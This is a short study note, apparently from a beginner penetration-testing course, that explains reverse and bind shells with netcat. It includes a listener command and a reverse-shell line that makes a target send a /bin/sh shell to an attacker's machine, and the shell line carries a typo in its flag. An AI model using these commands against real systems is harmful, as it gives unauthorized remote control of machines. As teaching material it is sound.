# Shells

* A shell is just access to a machine.

## Reverse Shell
* Reverses shell is when a victim connects to us.
  * A victim connects to us, taget connects to attackbox.
  * nc -lvp 4444
    * **N**et**C**at **L**istening **V**erbose on **P**ort 4444 
    * This means we are opening port 4444 on our machine, 
  * nc *.*.*.* 4444 -3 /bin/sh
    * and we are getting the victim to connect to our machine on port 4444.
    * when they do that, they establish a /bin/sh (shell terminal)

We are making use of an exploit that will cause the targets machine to do all this for us.

Most common shell is  reverse shell, will use a revese shell 95% of the time. Using a tool called netcat. 
All we do with a reverse shell is listen. (and the target will start transmitting information to us)

![image](https://user-images.githubusercontent.com/8808090/132905727-4df0858c-dcb6-4cab-ae4b-464e84989ead.png)


## Bind Shell
* We open a port on the target and then we connect to it
* we fire off an exploit which will open a port and wait for us to connect
* once connected they we can establish a shell.

Best for when we want to get through our own firewall or security settings.

![image](https://user-images.githubusercontent.com/8808090/132906390-2d38c09c-85d3-461e-9f46-4832a6451fe4.png)
